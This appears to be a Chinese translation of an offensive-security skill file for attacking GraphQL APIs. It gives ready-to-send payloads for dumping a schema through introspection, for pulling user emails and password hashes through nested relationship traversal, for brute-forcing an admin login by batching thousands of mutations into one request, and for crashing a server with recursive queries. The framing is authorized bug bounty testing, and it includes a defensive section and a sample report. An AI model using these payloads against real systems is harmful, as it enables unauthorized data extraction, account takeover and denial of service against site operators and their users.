---
name: graphql-injection-introspection
title: GraphQL 安全与内省
description: 通过利用内省（Introspection）查询导出整个数据库 Schema、执行查询批处理以绕过速率限制（暴力破解），以及借助图关系滥用提取深层嵌套的未授权数据，来识别并利用 GraphQL API 漏洞。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [graphql, introspection, api-security, query-batching, data-exfiltration, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/graphql-injection-introspection/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# GraphQL 安全与内省

## 使用场景
- 当拦截发往 `/graphql`、`/v1/graphql` 或 `/api/graphql` 的 POST 请求的 Web 流量时。
- 当请求中包含 `{"query": "query { ... }"}` 或 `{"variables": {...}}` 这类 JSON 结构时。
- 用于快速梳理整个应用数据模型（内省），或通过利用深层关系嵌套来测试 IDOR/BOLA。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：检测 GraphQL 并启用内省

```graphql
# 概念：与 REST 不同，GraphQL 只使用单个端点。如果启用了"内省"，
# GraphQL 服务器会逐字向任何请求者解释其整个结构（所有查询、变更
# 和对象类型）。

# 1. 标准内省查询（通过 POST /graphql 发送）
{"query":"\n    query IntrospectionQuery {\n      __schema {\n        queryType { name }\n        mutationType { name }\n        subscriptionType { name }\n        types {\n          ...FullType\n        }\n        directives {\n          name\n          description\n          locations\n          args {\n            ...InputValue\n          }\n        }\n      }\n    }\n\n    fragment FullType on __Type {\n      kind\n      name\n      description\n      fields(includeDeprecated: true) {\n        name\n        description\n        args {\n          ...InputValue\n        }\n        type {\n          ...TypeRef\n        }\n        isDeprecated\n        deprecationReason\n      }\n      inputFields {\n        ...InputValue\n      }\n      interfaces {\n        ...TypeRef\n      }\n      enumValues(includeDeprecated: true) {\n        name\n        description\n        isDeprecated\n        deprecationReason\n      }\n      possibleTypes {\n        ...TypeRef\n      }\n    }\n\n    fragment InputValue on __InputValue {\n      name\n      description\n      type { ...TypeRef }\n      defaultValue\n    }\n\n    fragment TypeRef on __Type {\n      kind\n      name\n      ofType {\n        kind\n        name\n        ofType {\n          kind\n          name\n          ofType {\n            kind\n            name\n            ofType {\n              kind\n              name\n              ofType {\n                kind\n                name\n                ofType {\n                  kind\n                  name\n                  ofType {\n                    kind\n                    name\n                  }\n                }\n              }\n            }\n          }\n        }\n      }\n    }\n  "}

# 2. 结果分析：
# 如果成功，你将收到一份包含该 Schema 的庞大 JSON 转储。
# 复制该 JSON 并载入 GraphQL Voyager（可视化的图）或 InQL（Burp 扩展）等工具，以可视化方式梳理数据库。
```

### 阶段 2：利用图关系（IDOR）

```graphql
# 概念：开发者可能对 `user(id: 5)` 查询做了保护。但如果 `company`
# 拥有一个指回 `users` 的关系字段呢？你可以通过反向遍历该图
# 来绕过授权检查。

# 假设我们未被授权查询其他用户：
query {
  user(id: 1) { email } # 返回错误：拒绝访问
}

# 恶意的嵌套遍历：
# 我们查询一个公开的公司，然后请求其员工列表，从而仍然拿到用户数据！
query {
  company(id: 99) {
    name
    employees {
      id
      email
      password_hash
    }
  }
}
# 结果：成功提取了所有电子邮件地址与哈希值！
```

### 阶段 3：查询批处理（速率限制绕过 / 暴力破解）

```json
# 概念：GraphQL 支持"查询批处理"，允许客户端在单个 HTTP 请求中发送
# 多条查询组成的数组。这彻底击穿了传统基于 IP 的 WAF
# HTTP 速率限制。

# 标准速率限制只看到 ONE（一个）传入的 HTTP 请求。但在这个请求内部……
[
  {"query": "mutation { login(user: \"admin\", pass: \"12345\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"admin123\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"admin1234\") { token } }"}
  // ... 在这个 JSON 数组里粘贴 50,000 条查询
]

# 我们在单个网络数据包中执行了 50,000 次登录尝试。
```

### 阶段 4：拒绝服务（深层嵌套查询）

```graphql
# 概念：由于 GraphQL 动态处理关系，攻击者可以请求无限递归的关系，
# 从而使后端服务器的 CPU/内存崩溃。

query {
  author(id: 1) {
    books {
      author {
        books {
          author {
            books {
              author {
                name    # 重复 100 次，直到后端内存耗尽（OOM 崩溃）
              }
            }
          }
        }
      }
    }
  }
}
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Locate /graphql Endpoint] --> B{Run Introspection Query}
    B -->|Enabled| C[Export Schema. Map internal structure.]
    B -->|Disabled| D[Fuzz field names via Field Suggestion errors ('Did you mean...?')]
    C --> E[Test Nested Data Extraction IDORs]
    C --> F[Test Aliased Query Batching for Brute Force]
    C --> G[Test Recursive Denial of Service]
```


## 🔵 蓝队检测与防御
- **禁用内省**：生产环境必须全局严格禁用内省。内省是为开发和调试设计的，不是供公众消费的。
- **实施深度限制**：在 GraphQL 引擎（Apollo/Relay）中强制查询深度限制（例如最多 5 层嵌套关系），以防止递归拒绝服务攻击。
- **禁用批处理**：除非前端客户端出于性能原因确有需要，否则应禁用基于数组的查询批处理，以防止无节制的暴力破解与 WAF 规避。
- **解析器层授权**：不要在顶层查询路径上做数据访问授权。授权必须在节点/解析器层执行，这样通过 `company.employees` 访问 `user` 时，检查的权限与直接查询 `user(id: 5)` 完全相同。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| GraphQL | 一种替代 REST 的查询语言 API 架构，允许客户端精确请求其所需的数据负载，不多也不少 |
| 内省（Introspection） | 一种内置系统，允许 GraphQL 客户端向 GraphQL 服务器查询底层 Schema 与类型的信息 |
| 查询批处理（Query Batching） | 在单个 HTTP POST 请求中发送由多个不同 GraphQL 操作组成的数组 |
| 解析器（Resolver） | 后端代码中的一个函数，负责为 GraphQL Schema 中某个特定字段获取数据 |

## 输出格式
```
漏洞赏金报告：通过 GraphQL 批处理绕过 WAF 速率限制
=============================================================
漏洞：应用层拒绝服务与认证绕过
严重程度：高（CVSS 7.5）
目标：POST /graphql

描述：
认证端点使用 GraphQL 变更（`loginMutation`）处理用户登录。虽然 Cloudflare 边缘 WAF 将 HTTP 请求限制为每分钟 10 次，但后端 GraphQL 服务器（Apollo）允许查询批处理。攻击者可以构造单个 HTTP 请求，其中包含由 5,000 条不同登录变更组成的数组，从而完全绕过 HTTP 速率限制器，执行大规模暴力破解攻击。

复现步骤：
1. 拦截一个标准登录请求。
2. 将 JSON 负载从单个对象 `{ "query": "mutation { login..." }` 修改为 JSON 数组：
   `[ {"query": "mutation... pass='1'"}, {"query": "mutation... pass='2'"} ]`
3. 转发该请求。
4. 服务器返回一个由认证失败结果组成的数组，并在其中依次包含成功的授权令牌。

影响：
立即绕过了暴力破解防护，允许快速进行凭据填充，最终导致账户接管（ATO）。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[GraphQL API vulnerabilities](https://portswigger.net/web-security/graphql)
- PayloadAllTheThings：[GraphQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection)
- InQL：[GraphQL 安全测试工具](https://github.com/doyensec/inql)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/graphql-injection-introspection/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
